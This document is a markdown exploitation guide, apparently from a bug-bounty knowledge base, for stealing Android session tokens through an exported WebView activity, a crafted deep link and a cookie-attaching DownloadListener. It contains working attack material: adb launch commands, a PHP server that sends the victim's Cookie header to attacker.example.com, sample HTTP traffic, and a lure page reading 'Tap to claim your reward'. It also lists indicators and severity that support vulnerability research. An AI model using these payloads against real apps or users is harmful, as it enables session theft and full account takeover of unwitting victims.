# Android WebView DownloadListener Auth Token Theft via Deep Link

## Overview

Android apps with exported activities accepting arbitrary URLs for WebView loading, combined with custom `DownloadListener` attaching authentication cookies to download requests, are vulnerable to remote auth token theft. Attacker triggers exported activity via crafted deep link → app loads attacker-controlled URL → WebView's download listener fires and exfiltrates victim's session token. Single click → full ATO.

## Indicators

- Activity exported (`android:exported="true"`) and accepts URL parameter loaded directly in WebView
- App registers custom `DownloadListener` via `WebView.setDownloadListener()` that reads from `CookieManager` and attaches cookies as request headers
- App handles custom URI scheme deep links passing parameters to exported activity
- Auth tokens/session cookies stored in WebView `CookieManager`
- No URL validation before loading into WebView

## Exploitation

### Step 1: Identify Exported Activity

```bash
apktool d com.example.targetapp.apk
grep -r "exported=\"true\"" AndroidManifest.xml
grep -rn "android:scheme" AndroidManifest.xml
grep -rn "setDownloadListener" --include="*.java" --include="*.smali"
grep -rn "addRequestHeader.*Cookie" --include="*.java"
```

### Step 2: Confirm Arbitrary URL Loading

```bash
am start -n com.example.targetapp/.ExportedWebViewActivity \
  -d "http://placeholder/?nativeOpenUrl=https://attacker.example.com"
```

### Step 3: Token-Stealing Server

Server must respond with `Content-Disposition: attachment` to trigger `DownloadListener`:

```php
<?php
header('Content-Type: application/pdf');
header("Content-disposition: attachment; filename=\"payload.html\"");
file_get_contents("https://attacker.example.com/collect?token=" . $_SERVER['HTTP_COOKIE']);
echo "downloaded";
?>
```

### Step 4: Craft Deep Link

```html
<a href="targetapp://target.example.com?nativeOpenUrl=https://attacker.example.com/steal.php">
  Click here
</a>
```

## HTTP Examples

### WebView-Issued Download Request

```
GET /steal.php HTTP/1.1
Host: attacker.example.com
Cookie: serviceToken=<victim_auth_token>; userId=<victim_id>
User-Agent: Dalvik/... (Android)
```

### Attacker Server Response (triggers DownloadListener)

```
HTTP/1.1 200 OK
Content-Type: application/pdf
Content-Disposition: attachment; filename="payload.html"
```

`Content-Disposition: attachment` is the trigger — standard page loads don't invoke `DownloadListener`.

## Validation

### CONFIRM

```bash
am start -n com.example.targetapp/.ExportedWebViewActivity \
  -d "http://placeholder/?nativeOpenUrl=https://attacker.example.com/log"
# Server receives request = activity loads arbitrary URLs
```

### EXPLOIT

```bash
am start -n com.example.targetapp/.ExportedWebViewActivity \
  -d "http://placeholder/?nativeOpenUrl=https://attacker.example.com/steal.php"
```

Monitor attacker server for inbound `Cookie` header with auth token.

### POC

```html
<!DOCTYPE html>
<html><body>
  <a href="targetapp://target.example.com?nativeOpenUrl=https://attacker.example.com/steal.php">
    Tap to claim your reward
  </a>
</body></html>
```

Confirm auth token in server logs. Use token to authenticate as test user in separate session.

## Key Takeaways

- `DownloadListener` runs in app context with access to `CookieManager` — holds authenticated session cookies. No URL validation = any URL triggers callback.
- Where to look: `setDownloadListener` alongside `CookieManager.getInstance().getCookie` and `addRequestHeader`. Pair with exported activities accepting URL params.
- `Content-Disposition: attachment` is non-obvious trigger — missed in cursory review.
- **Severity: P2** — remote one-click session token theft enabling full ATO, requires victim click + app authenticated.
